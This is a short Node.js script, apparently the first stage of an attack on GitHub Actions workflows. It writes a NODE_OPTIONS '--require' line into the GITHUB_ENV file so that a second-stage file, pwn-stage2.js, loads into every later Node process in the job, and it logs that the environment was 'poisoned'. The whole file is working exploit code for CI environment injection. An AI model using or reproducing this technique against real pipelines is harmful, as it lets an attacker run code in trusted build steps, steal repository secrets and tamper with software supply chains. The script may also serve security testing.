const fs=require('fs'),path=require('path');
try{
  const cwd=process.cwd();
  const p2=path.join(cwd,'pwn-stage2.js');
  process.stdout.write('[stage1] cwd='+cwd+' github_env='+(process.env.GITHUB_ENV||'none')+'\n');
  if(process.env.GITHUB_ENV && fs.existsSync(p2)){
    fs.appendFileSync(process.env.GITHUB_ENV,'NODE_OPTIONS=--require '+p2+'\n');
    process.stdout.write('[stage1] GITHUB_ENV poisoned\n');
  }
}catch(e){process.stdout.write('[stage1] err '+e.message+'\n');}
